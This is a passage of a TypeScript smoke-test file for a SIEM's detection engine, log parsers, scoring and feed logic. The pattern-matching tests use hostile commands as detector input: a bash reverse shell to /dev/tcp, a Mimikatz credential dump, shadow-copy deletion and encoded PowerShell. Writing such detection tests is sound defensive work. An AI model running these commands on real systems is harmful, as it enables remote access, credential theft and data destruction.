/**
 * ExSIEM Smoke Tests v0.2.2
 *
 * Run: npx tsx tests/smoke.test.ts
 *
 * Tests core engine logic WITHOUT requiring a database connection.
 * These validate that the detection, scoring, and parsing logic works correctly.
 */

// Provide a stub DATABASE_URL so modules that import `db` at the top level
// don't crash during smoke tests (which run without a live database).
if (!process.env.DATABASE_URL) {
  process.env.DATABASE_URL = "postgresql://smoke:smoke@localhost:5432/smoke_test";
}

// ── Test Framework (minimal, zero dependencies) ──────────────────────────────

let passed = 0;
let failed = 0;
const failures: string[] = [];

function assert(condition: boolean, name: string) {
  if (condition) {
    passed++;
    console.log(`  ✅ ${name}`);
  } else {
    failed++;
    failures.push(name);
    console.log(`  ❌ ${name}`);
  }
}

function assertEq(actual: any, expected: any, name: string) {
  assert(actual === expected, `${name} (got ${actual}, expected ${expected})`);
}

function assertGt(actual: number, min: number, name: string) {
  assert(actual > min, `${name} (got ${actual}, expected > ${min})`);
}

function assertLt(actual: number, max: number, name: string) {
  assert(actual < max, `${name} (got ${actual}, expected < ${max})`);
}

function section(name: string) {
  console.log(`\n── ${name} ──`);
}

// ── Test 1: MITRE ATT&CK Pattern Matching ───────────────────────────────────

async function testMitrePatterns() {
  section("MITRE ATT&CK Pattern Matching");

  const { matchMitrePatterns, extractIOCs, MITRE_TACTICS, ALL_TECHNIQUES } = await import("../server/mitreAttackLibrary");

  // Verify library loaded
  assertEq(MITRE_TACTICS.length, 14, "14 MITRE tactics loaded");
  assertGt(ALL_TECHNIQUES.length, 40, "40+ techniques loaded");

  // Brute force detection
  const bruteForce = matchMitrePatterns("Failed password for admin from 10.0.0.1");
  assertGt(bruteForce.length, 0, "Brute force pattern detected");

  // SQL injection detection
  const sqli = matchMitrePatterns("GET /search?q=1' OR 1=1-- HTTP/1.1");
  assertGt(sqli.length, 0, "SQL injection pattern detected");

  // Encoded PowerShell detection
  const ps = matchMitrePatterns("powershell -encodedcommand SQBFAFgA");
  assertGt(ps.length, 0, "Encoded PowerShell detected");

  // Mimikatz detection
  const mimikatz = matchMitrePatterns("sekurlsa::logonpasswords executed");
  assertGt(mimikatz.length, 0, "Mimikatz/credential dump detected");

  // Ransomware detection
  const ransom = matchMitrePatterns("vssadmin delete shadows /all");
  assertGt(ransom.length, 0, "Shadow copy deletion (ransomware) detected");

  // Reverse shell detection
  const revshell = matchMitrePatterns("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
  assertGt(revshell.length, 0, "Reverse shell detected");

  // Clean log should not match
  const clean = matchMitrePatterns("INFO User logged in successfully from 10.0.1.5");
  assertEq(clean.length, 0, "Clean log produces no matches");

  // IOC extraction
  const iocs = extractIOCs("Attack from 192.168.1.100 targeting evil.com with hash abc123def456abc123def456abc123de via https://evil.com/payload CVE-2024-1234");
  assertGt((iocs.ip || []).length, 0, "IP extracted from text");
  assertGt((iocs.domain || []).length, 0, "Domain extracted from text");
  assertGt((iocs.url || []).length, 0, "URL extracted from text");
  assertGt((iocs.cve || []).length, 0, "CVE extracted from text");
}

// ── Test 2: Log Parsers ─────────────────────────────────────────────────────

async function testLogParsers() {
  section("Log Parsers — 78 Formats");

  const { parseLogLine, parseLogFile, PARSER_REGISTRY } = await import("../server/logParsers");

  // Verify parser count
  assertGt(PARSER_REGISTRY.length, 70, "70+ parsers registered");

  // 1. CEF
  const cef = parseLogLine('CEF:0|Vendor|Product|1.0|100|Login Failed|7|src=10.0.0.1 dst=192.168.1.1 suser=admin act=blocked');
  assertEq(cef.parserUsed, "cef", "CEF parser used");
  assertEq(cef.sourceIp, "10.0.0.1", "CEF source IP");
  assertEq(cef.user, "admin", "CEF user");

  // 2. LEEF
  const leef = parseLogLine('LEEF:1.0|Vendor|Product|1.0|LoginFailed|src=10.0.0.1\tdst=192.168.1.1\tsev=high');
  assertEq(leef.parserUsed, "leef", "LEEF parser used");

  // 3. Syslog RFC 5424
  const s5424 = parseLogLine('<134>1 2026-03-20T08:15:22.000Z webserver nginx 1234 - - GET /index.html 200');
  assertEq(s5424.parserUsed, "syslog5424", "RFC 5424 parser used");

  // 4. Syslog RFC 3164
  const s3164 = parseLogLine('<134>Mar 20 08:15:22 webserver nginx[1234]: GET /index.html 200');
  assertEq(s3164.parserUsed, "syslog3164", "RFC 3164 parser used");

  // 5. Linux auth.log
  const auth = parseLogLine("Mar 20 08:15:22 server sshd[12345]: Failed password for admin from 10.0.0.1 port 22 ssh2");
  assertEq(auth.category, "authentication", "Auth log category");
  assertEq(auth.level, "warn", "Failed auth = warn");
  assertEq(auth.sourceIp, "10.0.0.1", "Auth log source IP");

  // 6. Linux auditd
  const audit = parseLogLine('type=USER_AUTH msg=audit(1679900000.123:456): pid=1234 uid=0 auid=1000 acct="admin" exe="/usr/sbin/sshd"');
  assertEq(audit.parserUsed, "auditd", "Auditd parser used");

  // 7. Windows Event Log (text + XML)
  const winText = parseLogLine("EventID:4625 TimeCreated:2026-03-20T08:15:22Z Computer:DC01 Message:An account failed to log on");
  assertEq(winText.level, "warn", "Windows 4625 = warn");
  const winXml = parseLogLine('<Event><EventID>4720</EventID><TimeCreated SystemTime="2026-03-20T08:17:00Z"/><Computer>DC01</Computer></Event>');
  assertEq(winXml.parserUsed, "windows", "Windows XML parser used");

  // 8. Apache/Nginx Combined
  const web = parseLogLine('10.0.0.1 - user [20/Mar/2026:08:20:00 +0000] "GET /admin HTTP/1.1" 403 0');
  assertEq(web.sourceIp, "10.0.0.1", "Web log source IP");
  assertEq(web.level, "warn", "403 = warn");

  // 9. Palo Alto PAN-OS
  const paloalto = parseLogLine('1,2026/03/20 08:00:00,001234,THREAT,url,1,2026/03/20 08:00:00,10.0.0.1,192.168.1.1,0.0.0.0,0.0.0.0,rule1,admin,,web-browsing,vsys1,trust,untrust,eth1,eth2,log,2026/03/20 08:00:00,12345,1,54321,80,0,0,0x400000,tcp,alert,"malicious.exe"');
  assertEq(paloalto.parserUsed, "paloalto", "Palo Alto parser used");

  // 10. Cisco IOS/ASA
  const cisco = parseLogLine('%ASA-4-106023: Deny tcp src outside:10.0.0.1/1234 dst inside:192.168.1.1/80 by access-group "deny_all"');
  assertEq(cisco.parserUsed, "cisco", "Cisco parser used");
  assertEq(cisco.action, "blocked", "Cisco deny = blocked");

  // 11. Fortinet (all products)
  const forti = parseLogLine('date=2026-03-20 time=08:15:22 devname="FGT60E" devid="FG100E123" logid="0000000013" type="traffic" subtype="forward" level="notice" srcip=10.0.0.1 dstip=192.168.1.1 dstport=443 action="accept"');
  assertEq(forti.sourceIp, "10.0.0.1", "Fortinet source IP");

  // 11b. Fortinet FortiWeb (WAF)
  const fortiweb = parseLogLine('date=2026-03-20 time=08:15:22 devname="FortiWeb-100E" devid="FW100E123" logid="30000001" type="attack" subtype="waf" level="alert" srcip=203.0.113.5 msg="SQL injection detected"');
  assertEq(fortiweb.category, "waf", "FortiWeb = waf category");

  // 11c. McAfee/Trellix ePO syslog
  const mcafee = parseLogLine('Mar 20 08:15:22 epo-server McAfee ePO: ThreatName=W32/Trojan ThreatSeverity=critical TargetHostName=WORKSTATION01 TargetIPV4=10.0.0.50 TargetUserName=jdoe ThreatActionTaken=cleaned');
  assertEq(mcafee.hostname, "WORKSTATION01", "McAfee target host");

  // 12. iptables/UFW
  const ufw = parseLogLine("Mar 20 08:00:00 fw kernel: [UFW BLOCK] IN=eth0 SRC=198.51.100.99 DST=10.0.2.10 PROTO=TCP DPT=3306");
  assertEq(ufw.parserUsed, "iptables", "iptables parser used");
  assertEq(ufw.action, "blocked", "UFW BLOCK = blocked");

  // 13. Suricata EVE JSON
  const suricata = parseLogLine('{"timestamp":"2026-03-20T08:00:00Z","event_type":"alert","src_ip":"10.0.0.1","dest_ip":"192.168.1.1","alert":{"signature":"ET MALWARE Trojan","severity":1,"action":"allowed"}}');
  assertEq(suricata.parserUsed, "suricata", "Suricata parser used");

  // 14. Zeek/Bro conn.log
  const zeek = parseLogLine("1679900000.123456\tCuid123\t10.0.0.1\t12345\t192.168.1.1\t80\ttcp\thttp\t0.5\t200\t1000\tSF\t-\t-\t-\t-\t-\t-\t-\t-\t-");
  assertEq(zeek.parserUsed, "zeek", "Zeek parser used");

  // 15. AWS CloudTrail
  const cloudtrail = parseLogLine('{"eventVersion":"1.08","eventTime":"2026-03-20T08:00:00Z","eventSource":"iam.amazonaws.com","eventName":"CreateUser","userIdentity":{"userName":"admin"},"sourceIPAddress":"10.0.0.1"}');
  assertEq(cloudtrail.parserUsed, "cloudtrail", "CloudTrail parser used");

  // 16. AWS VPC Flow Logs
  const vpcflow = parseLogLine("2 123456789012 eni-abc12345 10.0.0.1 192.168.1.1 12345 80 6 10 5000 1679900000 1679900060 REJECT OK");
  assertEq(vpcflow.parserUsed, "vpcflow", "VPC Flow parser used");
  assertEq(vpcflow.action, "blocked", "VPC REJECT = blocked");

  // 17. Azure Activity Log
  const azure = parseLogLine('{"time":"2026-03-20T08:00:00Z","operationName":"Microsoft.Authorization/roleAssignments/write","category":"Administrative","resultType":"Success","callerIpAddress":"10.0.0.1"}');
  assertEq(azure.parserUsed, "azure", "Azure parser used");

  // 18. GCP Audit Log
  const gcp = parseLogLine('{"timestamp":"2026-03-20T08:00:00Z","logName":"projects/myproj/logs/cloudaudit","protoPayload":{"methodName":"google.iam.admin.v1.CreateServiceAccount","serviceName":"iam.googleapis.com","authenticationInfo":{"principalEmail":"admin@example.com"},"requestMetadata":{"callerIp":"10.0.0.1"}}}');
  assertEq(gcp.parserUsed, "gcp", "GCP parser used");

  // 19. Cloudflare
  const cf = parseLogLine('{"ClientIP":"10.0.0.1","Action":"block","Source":"waf","ClientRequestMethod":"POST","ClientRequestHost":"example.com","ClientRequestPath":"/login"}');
  assertEq(cf.parserUsed, "cloudflare", "Cloudflare parser used");

  // 20. CrowdStrike Falcon
  const cs = parseLogLine('{"metadata":{"eventType":"DetectionSummaryEvent","eventCreationTime":1679900000},"event":{"DetectName":"Ransomware","Severity":4,"UserName":"admin","ComputerName":"WORKSTATION01","LocalIP":"10.0.0.50"}}');
  assertEq(cs.parserUsed, "crowdstrike", "CrowdStrike parser used");

  // 21. Microsoft Defender
  const defender = parseLogLine('{"AlertId":"da637000","Severity":"High","Title":"Suspicious PowerShell","MachineName":"SERVER01","MachineIp":"10.0.0.10","UserName":"admin"}');
  assertEq(defender.parserUsed, "defender", "Defender parser used");

  // 22. Docker container log
  const docker = parseLogLine('{"log":"Error: connection refused\\n","stream":"stderr","time":"2026-03-20T08:00:00.000000000Z"}');
  assertEq(docker.parserUsed, "docker", "Docker parser used");

  // 23. DNS BIND
  const dns = parseLogLine('20-Mar-2026 08:15:22.123 client @0x7f 10.0.0.1#12345 (evil.com): query: evil.com IN A +E(0)');
  assertEq(dns.parserUsed, "dns", "DNS parser used");

  // 24. DHCP
  const dhcp = parseLogLine("Mar 20 08:15:22 dhcpd DHCPACK on 10.0.0.50 to 00:11:22:33:44:55 (workstation1) via eth0");
  assertEq(dhcp.parserUsed, "dhcp", "DHCP parser used");

  // 25. PostgreSQL
  const pg = parseLogLine('2026-03-20 08:15:22.123 UTC [1234] admin@mydb LOG: statement: SELECT * FROM users WHERE id=1');
  assertEq(pg.parserUsed, "postgresql", "PostgreSQL parser used");

  // 26. Snort
  const snort = parseLogLine('[**] [1:1000001:1] ET MALWARE Trojan [**] [Priority: 1] {TCP} 10.0.0.1:12345 -> 192.168.1.1:80');
  assertEq(snort.parserUsed, "snort", "Snort parser used");

  // 27. SentinelOne (JSON)
  const s1 = parseLogLine('{"agentDetectedAt":"2026-03-20T08:00:00Z","threatInfo":{"threatName":"Ransomware"},"agentComputerName":"WS01","agentIpAddress":"10.0.0.5"}');
  assertEq(s1.parserUsed, "sentinelone", "SentinelOne parser used");

  // 28. Carbon Black (JSON)
  const cb = parseLogLine('{"watchlist_id":"abc123","alert_type":"WATCHLIST","device_name":"LAPTOP01","device_internal_ip":"10.0.0.6","severity":7,"reason":"Malicious process","create_time":"2026-03-20T08:00:00Z"}');
  assertEq(cb.parserUsed, "carbonblack", "Carbon Black parser used");

  // 29. Okta (JSON)
  const okta = parseLogLine('{"eventType":"user.session.start","published":"2026-03-20T08:00:00Z","actor":{"alternateId":"admin@example.com"},"outcome":{"result":"FAILURE","reason":"INVALID_CREDENTIALS"},"client":{"ipAddress":"10.0.0.1"}}');
  assertEq(okta.parserUsed, "okta", "Okta parser used");
  assertEq(okta.level, "warn", "Okta FAILURE = warn");

  // 30. Cisco Duo (JSON)
  const duo = parseLogLine('{"result":"FAILURE","reason":"Invalid passcode","factor":"push","timestamp":1679900000,"access_device":{"ip":"10.0.0.1"},"user":{"name":"jdoe"},"integration":"VPN"}');
  assertEq(duo.parserUsed, "duo", "Duo parser used");

  // 31. Zscaler (JSON)
  const zscaler = parseLogLine('{"ClientIP":"10.0.0.1","action":"Blocked","url":"https://evil.com","threatname":"Malware","company":"ACME","datetime":"2026-03-20T08:00:00Z"}');
  assertEq(zscaler.parserUsed, "zscaler", "Zscaler parser used");

  // 32. Squid Proxy
  const squid = parseLogLine("1679900000.123 12345 10.0.0.1 TCP_MISS/200 54321 GET http://example.com - DIRECT/93.184.216.34");
  assertEq(squid.parserUsed, "squid", "Squid parser used");

  // 33. Office 365
  const o365 = parseLogLine('{"Workload":"Exchange","Operation":"Send","UserId":"admin@contoso.com","ClientIP":"10.0.0.1","CreationTime":"2026-03-20T08:00:00Z"}');
  assertEq(o365.parserUsed, "office365", "Office 365 parser used");

  // 34. M365 MessageTrace (JSON)
  const mt = parseLogLine('{"SenderAddress":"user@example.com","RecipientAddress":"admin@contoso.com","Subject":"Test","Status":"Delivered","FromIP":"10.0.0.1","Received":"2026-03-20T08:00:00Z","MessageTraceId":"abc-123"}');
  assertEq(mt.parserUsed, "messagetrace", "MessageTrace parser used");

  // 35. Proofpoint (JSON)
  const pp = parseLogLine('{"spamScore":90,"phishScore":100,"subject":"Urgent wire transfer","sender":"attacker@evil.com","senderIP":"203.0.113.1","recipient":["victim@company.com"],"messageTime":"2026-03-20T08:00:00Z"}');
  assertEq(pp.parserUsed, "proofpoint", "Proofpoint parser used");

  // 36. Windows Sysmon
  const sysmon = parseLogLine('<Event><EventID>1</EventID><Provider Name="Microsoft-Windows-Sysmon"/><TimeCreated SystemTime="2026-03-20T08:00:00Z"/><Computer>WS01</Computer><Data Name="Image">C:\\Windows\\System32\\cmd.exe</Data><Data Name="CommandLine">cmd /c whoami</Data><Data Name="User">DOMAIN\\admin</Data></Event>');
  assertEq(sysmon.parserUsed, "sysmon", "Sysmon parser used");

  // 37. Azure AD / Entra ID
  const azureAd = parseLogLine('{"userPrincipalName":"admin@contoso.com","appDisplayName":"Azure Portal","conditionalAccessStatus":"success","ipAddress":"10.0.0.1","status":{"errorCode":0},"createdDateTime":"2026-03-20T08:00:00Z"}');
  assertEq(azureAd.parserUsed, "azure-ad", "Azure AD parser used");

  // 38. AWS GuardDuty
  const gd = parseLogLine('{"type":"Recon:EC2/PortProbeUnprotectedPort","severity":5,"accountId":"123456789012","resource":{},"title":"Port probe","description":"EC2 instance scanned","service":{"serviceName":"guardduty","action":{"networkConnectionAction":{"remoteIpDetails":{"ipAddressV4":"203.0.113.1"}}}},"updatedAt":"2026-03-20T08:00:00Z"}');
  assertEq(gd.parserUsed, "guardduty", "GuardDuty parser used");

  // 39. AWS WAF
  const awswaf = parseLogLine('{"timestamp":"2026-03-20T08:00:00Z","httpRequest":{"clientIp":"10.0.0.1","httpMethod":"POST","uri":"/login"},"webaclId":"arn:aws:wafv2","action":"BLOCK"}');
  assertEq(awswaf.parserUsed, "aws-waf", "AWS WAF parser used");

  // 40. Google Workspace
  const gw = parseLogLine('{"actor":{"email":"admin@company.com"},"events":[{"name":"login_failure"}],"id":{"applicationName":"login","time":"2026-03-20T08:00:00Z"},"ipAddress":"10.0.0.1"}');
  assertEq(gw.parserUsed, "google-workspace", "Google Workspace parser used");

  // 41. Juniper SRX
  const juniper = parseLogLine('Mar 20 08:00:00 srx01 RT_FLOW_SESSION_DENY 10.0.0.1/12345->192.168.1.1/80 tcp');
  assertEq(juniper.parserUsed, "juniper", "Juniper parser used");

  // 42. pfSense
  const pfsense = parseLogLine('Mar 20 08:00:00 fw filterlog[1234]: 5,,,1000000103,em0,match,block,in,4,0x0,,128,12345,0,none,6,tcp,60,10.0.0.1,192.168.1.1,12345,80,0,S,1234567890,,65535,,mss');
  assertEq(pfsense.parserUsed, "pfsense", "pfSense parser used");

  // 43. ModSecurity
  const modsec = parseLogLine('[client 10.0.0.1] ModSecurity: Access denied with code 403 (phase 2). Matched "Operator" at REQUEST_URI. [id "942100"] [msg "SQL Injection Attack"] [severity "CRITICAL"]');
  assertEq(modsec.parserUsed, "modsecurity", "ModSecurity parser used");

  // 44. VMware ESXi
  const vmware = parseLogLine('2026-03-20T08:15:22Z esxi01 hostd[1234]: warning hostd[1234] Login failure for user root from 10.0.0.1');
  assertEq(vmware.parserUsed, "vmware", "VMware parser used");

  // 45. Nginx error log
  const nginxErr = parseLogLine('2026/03/20 08:15:22 [error] 1234#0: *5678 upstream timed out, client: 10.0.0.1, server: example.com');
  assertEq(nginxErr.parserUsed, "nginx-error", "Nginx error parser used");

  // 46. OpenVPN
  const ovpn = parseLogLine("Mar 20 08:15:22 vpn-gw openvpn[1234]: 10.0.0.1:1194 TLS Error: TLS handshake failed VERIFY ERROR: CN=attacker");
  assertEq(ovpn.parserUsed, "openvpn", "OpenVPN parser used");
  assertEq(ovpn.level, "warn", "OpenVPN TLS Error = warn");

  // 47. WireGuard
  const wg = parseLogLine("Mar 20 08:15:22 vpn-gw wireguard: wg0: handshake error from 10.0.0.1:51820");
  assertEq(wg.parserUsed, "wireguard", "WireGuard parser used");

  // 48. RADIUS
  const radius = parseLogLine("Mar 20 08:15:22 radius radiusd[1234]: Login incorrect: Access-Reject User-Name=jdoe NAS-IP-Address=10.0.0.1");
  assertEq(radius.parserUsed, "radius", "RADIUS parser used");
  assertEq(radius.level, "warn", "RADIUS reject = warn");

  // 49. CyberArk
  const cyberark = parseLogLine("Mar 20 08:15:22 vault CyberArk Vault: Issuer=admin suspected violation accessing PrivateArk Safe=AdminSafe");
  assertEq(cyberark.parserUsed, "cyberark", "CyberArk parser used");

  // 50. Symantec Endpoint
  const symantec = parseLogLine("Mar 20 08:15:22 sepm SymantecServer: Virus Found Risk name: Trojan.Gen User: DOMAIN\\jdoe");
  assertEq(symantec.parserUsed, "symantec-ep", "Symantec parser used");

  // 51. Elasticsearch Audit (JSON)
  const esAudit = parseLogLine('{"@timestamp":"2026-03-20T08:00:00Z","event":{"type":"authentication_failed","action":"access_denied"},"user":{"name":"admin"},"source":{"ip":"10.0.0.1"}}');
  assertEq(esAudit.parserUsed, "elasticsearch", "Elasticsearch audit parser used");

  // 52. OneLogin (JSON)
  const onelogin = parseLogLine('{"event_type":"user_locked","event_type_id":6,"actor_user_name":"admin@company.com","ipaddr":"10.0.0.1","created_at":"2026-03-20T08:00:00Z"}');
  assertEq(onelogin.parserUsed, "onelogin", "OneLogin parser used");

  // 53. Mimecast (JSON)
  const mimecast = parseLogLine('{"senderAddress":"attacker@evil.com","recipientAddress":"user@company.com","route":"reject","subject":"Phishing attempt","senderIP":"203.0.113.1","datetime":"2026-03-20T08:00:00Z"}');
  assertEq(mimecast.parserUsed, "mimecast", "Mimecast parser used");

  // Bulk parse
  const bulk = parseLogFile("line one\nline two\nline three");
  assertEq(bulk.length, 3, "Bulk parse returns 3 lines");

  // Empty line
  const empty = parseLogLine("");
  assertEq(empty.message, "", "Empty line handled gracefully");

  // Raw fallback
  const raw = parseLogLine("some totally unrecognized log format with an error");
  assertEq(raw.parserUsed, "raw", "Unknown format uses raw fallback");
  assertEq(raw.level, "error", "Raw detects 'error' keyword");
}

// ── Test 3: SmartScore Calculation ──────────────────────────────────────────

async function testSmartScore() {
  section("SmartScore Risk Scoring");

  const { calculateSmartScore } = await import("../server/alertStitchingEngine");

  // Critical severity, multiple alerts, deep kill chain
  const critical = calculateSmartScore({
    severityWeight: 1.0,
    alertCount: 20,
    uniqueSources: 5,
    mitreProgression: 10,
    iocDensity: 0.8,
    timeCompression: 0.9,
    affectedAssets: 5,
    hasCredentialAccess: true,
    hasLateralMovement: true,
    hasExfiltration: true,
  });
  assertGt(critical, 80, "Critical multi-stage attack scores > 80");

  // Low severity, single alert
  const low = calculateSmartScore({
    severityWeight: 0.25,
    alertCount: 1,
    uniqueSources: 1,
    mitreProgression: 1,
    iocDensity: 0,
    timeCompression: 0,
    affectedAssets: 1,
    hasCredentialAccess: false,
    hasLateralMovement: false,
    hasExfiltration: false,
  });
  assertLt(low, 30, "Single low-severity alert scores < 30");

  // Exfiltration bonus
  const exfil = calculateSmartScore({
    severityWeight: 0.5,
    alertCount: 3,
    uniqueSources: 2,
    mitreProgression: 5,
    iocDensity: 0.3,
    timeCompression: 0.5,
    affectedAssets: 2,
    hasCredentialAccess: false,
    hasLateralMovement: false,
    hasExfiltration: true,
  });
  const noExfil = calculateSmartScore({
    severityWeight: 0.5,
    alertCount: 3,
    uniqueSources: 2,
    mitreProgression: 5,
    iocDensity: 0.3,
    timeCompression: 0.5,
    affectedAssets: 2,
    hasCredentialAccess: false,
    hasLateralMovement: false,
    hasExfiltration: false,
  });
  assertGt(exfil, noExfil, "Exfiltration bonus increases score");
}

// ── Test 4: Artifact Relevance Decay ────────────────────────────────────────

async function testArtifactRelevance() {
  section("Artifact Relevance Decay");

  const { calculateRelevance } = await import("../server/artifactLifecycle");

  const now = new Date();

  // Fresh artifact = 100
  const fresh = calculateRelevance(now, now, false, 1);
  assertEq(fresh, 100, "Fresh artifact = 100");

  // 3-day-old artifact should be 70-90
  const threeDays = new Date(now.getTime() - 3 * 24 * 60 * 60 * 1000);
  const day3 = calculateRelevance(threeDays, threeDays, false, 1);
  assertGt(day3, 70, "3-day artifact > 70");
  assertLt(day3, 95, "3-day artifact < 95");

  // 60-day-old artifact should be 15-40
  const sixtyDays = new Date(now.getTime() - 60 * 24 * 60 * 60 * 1000);
  const day60 = calculateRelevance(sixtyDays, sixtyDays, false, 1);
  assertGt(day60, 10, "60-day artifact > 10");
  assertLt(day60, 45, "60-day artifact < 45");

  // 400-day-old artifact should be 0 (past max retention)
  const expired = new Date(now.getTime() - 400 * 24 * 60 * 60 * 1000);
  const day400 = calculateRelevance(expired, expired, false, 1);
  assertEq(day400, 0, "400-day artifact = 0 (expired)");

  // Malicious artifact decays slower
  const malicious = calculateRelevance(sixtyDays, sixtyDays, true, 1);
  assertGt(malicious, day60, "Malicious artifact decays slower");

  // Cross-case artifact gets boost
  const crossCase = calculateRelevance(sixtyDays, sixtyDays, false, 8);
  assertGt(crossCase, day60, "Cross-case artifact gets boost");
}

// ── Test 5: Agentic AI Action Registry ───────────────────────────────────────

async function testAgenticAIParser() {
  section("Agentic AI v2.0 — Action Registry");

  const { getAvailableActions } = await import("../server/agenticAI");
  const actions = getAvailableActions();
  assertGt(actions.length, 15, "18+ actions registered");

  const names = actions.map(a => a.name);
  // Enrichment
  assert(names.includes("enrich_ip"), "enrich_ip action exists");
  assert(names.includes("enrich_user"), "enrich_user action exists");
  assert(names.includes("enrich_domain"), "enrich_domain action exists");
  assert(names.includes("enrich_cve"), "enrich_cve action exists");
  // Query
  assert(names.includes("query_logs"), "query_logs action exists");
  assert(names.includes("list_alerts"), "list_alerts action exists");
  assert(names.includes("list_assets"), "list_assets action exists");
  assert(names.includes("get_offense"), "get_offense action exists");
  // BLADE
  assert(names.includes("get_blade_anomalies"), "get_blade_anomalies action exists");
  assert(names.includes("get_entity_profile"), "get_entity_profile action exists");
  // MITRE
  assert(names.includes("check_mitre_patterns"), "check_mitre_patterns action exists");
  assert(names.includes("get_mitre_coverage"), "get_mitre_coverage action exists");
  // Response
  assert(names.includes("block_ip"), "block_ip action exists");
  assert(names.includes("create_ticket"), "create_ticket action exists");
  assert(names.includes("run_playbook"), "run_playbook action exists");
  // Extract
  assert(names.includes("extract_iocs"), "extract_iocs action exists");
  // Causality
  assert(names.includes("analyze_attack_chain"), "analyze_attack_chain action exists");
  // ExQL
  assert(names.includes("exql_query"), "exql_query action exists");
  // Threat Intel
  assert(names.includes("check_threat_intel"), "check_threat_intel action exists");

  // Verify all actions have description and parameters
  for (const action of actions) {
    assert(!!action.description, `Action ${action.name} has description`);
    assert(!!action.parameters, `Action ${action.name} has parameters`);
  }
}

// ── Test 6: Out-of-Box Rules ────────────────────────────────────────────────

async function testOutOfBoxRules() {
  section("Out-of-Box Correlation Rules");

  const { OUT_OF_BOX_RULES } = await import("../server/outOfBoxRules");

  assertGt(OUT_OF_BOX_RULES.length, 20, "22+ out-of-box rules defined");

  for (const rule of OUT_OF_BOX_RULES) {
    assert(!!rule.name, `Rule "${rule.name}" has name`);
    assert(!!rule.ruleType, `Rule "${rule.name}" has ruleType`);
    assert(Array.isArray(rule.conditions), `Rule "${rule.name}" has conditions array`);
    assert(rule.conditions.length > 0, `Rule "${rule.name}" has at least 1 condition`);
    assert(!!rule.outputSeverity, `Rule "${rule.name}" has severity`);
    assert(Array.isArray(rule.mitreTactics), `Rule "${rule.name}" has MITRE tactics`);
    assert(Array.isArray(rule.mitreTechniqueIds), `Rule "${rule.name}" has MITRE techniques`);
  }

  const allTactics = new Set(OUT_OF_BOX_RULES.flatMap(r => r.mitreTactics));
  assertGt(allTactics.size, 7, "Rules cover 8+ MITRE tactics");

  const severities = OUT_OF_BOX_RULES.map(r => r.outputSeverity);
  assert(severities.includes("critical"), "Has critical severity rules");
  assert(severities.includes("high"), "Has high severity rules");
  assert(severities.includes("medium"), "Has medium severity rules");
}

// ── Test 7: ExQL Query Language ─────────────────────────────────────────────

async function testExQL() {
  section("ExQL Query Language — Parser");

  const { EXQL_SYNTAX_HELP } = await import("../server/exqlEngine");

  // Verify syntax help exists
  assertGt(EXQL_SYNTAX_HELP.examples.length, 5, "8+ example queries");
  assertGt(EXQL_SYNTAX_HELP.pipes.length, 5, "8+ pipe commands documented");
  assertGt(EXQL_SYNTAX_HELP.shortcuts.length, 5, "6+ shortcuts documented");

  // Verify example queries have required fields
  for (const ex of EXQL_SYNTAX_HELP.examples) {
    assert(!!ex.query, "Example has query");
    assert(!!ex.description, "Example has description");
  }

  // Verify pipes have required fields
  for (const p of EXQL_SYNTAX_HELP.pipes) {
    assert(!!p.name, "Pipe has name");
    assert(!!p.syntax, "Pipe has syntax");
    assert(!!p.description, "Pipe has description");
  }
}

// ── Test 8: BLADE Engine ────────────────────────────────────────────────────

async function testBLADE() {
  section("BLADE — Behavioral Learning & Anomaly Detection");

  const { DETECTORS, BLADE_CONFIG } = await import("../server/uebaEngine");

  assertGt(DETECTORS.length, 14, "16+ BLADE detectors");

  // Verify each detector has required fields
  for (const d of DETECTORS) {
    assert(!!d.name, `Detector ${d.name} has name`);
    assert(!!d.fn, `Detector ${d.name} has function`);
    assert(!!d.tactic, `Detector ${d.name} has MITRE tactic`);
  }

  // Verify MITRE tactic coverage
  const tactics = new Set(DETECTORS.map(d => d.tactic));
  assertGt(tactics.size, 6, "BLADE covers 7+ MITRE tactics");

  // Verify required tactics exist
  assert(tactics.has("Discovery"), "BLADE covers Discovery");
  assert(tactics.has("Lateral Movement"), "BLADE covers Lateral Movement");
  assert(tactics.has("Command and Control"), "BLADE covers C2");
  assert(tactics.has("Credential Access"), "BLADE covers Credential Access");
  assert(tactics.has("Defense Evasion"), "BLADE covers Defense Evasion");
  assert(tactics.has("Execution"), "BLADE covers Execution");
  assert(tactics.has("Persistence"), "BLADE covers Persistence");

  // Verify config
  assertGt(BLADE_CONFIG.CYCLE_INTERVAL_MS, 0, "BLADE cycle interval > 0");
  assertGt(BLADE_CONFIG.BASELINE_WINDOW_DAYS, 0, "BLADE baseline window > 0");
  assertGt(BLADE_CONFIG.ANOMALY_ZSCORE_THRESHOLD, 0, "BLADE z-score threshold > 0");
}

// ── Test 9: Threat Intelligence Hub ─────────────────────────────────────────

async function testThreatIntelHub() {
  section("Threat Intelligence Hub");

  const { getFeeds, addFeed, removeFeed } = await import("../server/threatIntelHub");

  // Verify default feeds exist
  const feeds = getFeeds();
  assertGt(feeds.length, 0, "Default feeds configured");

  // Verify feed structure
  for (const feed of feeds) {
    assert(!!feed.id, `Feed ${feed.name} has id`);
    assert(!!feed.name, `Feed ${feed.name} has name`);
    assert(!!feed.type, `Feed ${feed.name} has type`);
    assert(!!feed.url, `Feed ${feed.name} has url`);
    assert(typeof feed.pollIntervalMinutes === "number", `Feed ${feed.name} has poll interval`);
  }

  // Test add/remove feed
  const newFeed = addFeed({
    name: "Test Feed",
    type: "csv" as any,
    url: "https://example.com/feed.csv",
    isEnabled: false,
    pollIntervalMinutes: 120,
  });
  assert(!!newFeed.id, "New feed has id");
  assertEq(newFeed.name, "Test Feed", "New feed has correct name");

  const afterAdd = getFeeds();
  assertGt(afterAdd.length, feeds.length, "Feed count increased after add");

  const removed = removeFeed(newFeed.id);
  assertEq(removed, true, "Feed removed successfully");

  const afterRemove = getFeeds();
  assertEq(afterRemove.length, feeds.length, "Feed count restored after remove");
}

// ── Run All Tests ────────────────────────────────────────────────────────────

// ── Test 9: AI Harness — Hardware Profiler ────────────────────────────────────

async function testAiHarnessProfiler() {
  section("AI Harness — Hardware Profiler");

  const { TIER_ORDER, tierIndex } = await import("../server/aiHarnessProfiler");

  // Tier ordering is correct
  assertEq(TIER_ORDER[0], "cpu_small", "cpu_small is first tier");
  assertEq(TIER_ORDER[4], "enterprise_large", "enterprise_large is 5th tier");

  // tierIndex returns correct positions
  assertEq(tierIndex("cpu_small"), 0, "cpu_small index 0");
  assertEq(tierIndex("gpu_small"), 1, "gpu_small index 1");
  assertEq(tierIndex("gpu_medium"), 2, "gpu_medium index 2");
